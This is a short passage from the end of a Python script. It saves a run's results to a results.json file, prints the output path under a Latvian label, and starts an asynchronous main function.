    (OUT / 'results.json').write_text(json.dumps(run.results, ensure_ascii=False, indent=1), encoding='utf-8', errors='backslashreplace')
    print('Rezultāti:', OUT / 'results.json')


if __name__ == '__main__':
    asyncio.run(main())
